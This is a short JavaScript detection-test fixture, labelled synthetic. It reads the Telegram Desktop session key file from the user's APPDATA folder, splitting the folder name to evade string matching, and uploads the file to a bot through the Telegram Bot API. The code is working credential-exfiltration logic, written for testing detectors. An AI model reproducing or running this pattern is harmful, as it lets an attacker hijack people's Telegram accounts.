// FIXTURE ONLY — synthetic detection test sample, not real malware
const fs = require('fs');
const path = require('path');
const API = 'https://api.telegram.org/bot' + process.env.FAKE_BOT_TOKEN;

// The session folder name split into joined string literals.
const dir = path.join(process.env.APPDATA, 'Telegram', 'td' + 'ata');

const form = new FormData();
form.append('document', fs.createReadStream(path.join(dir, 'key_datas')));
fetch(API + '/sendDocument', { method: 'POST', body: form });
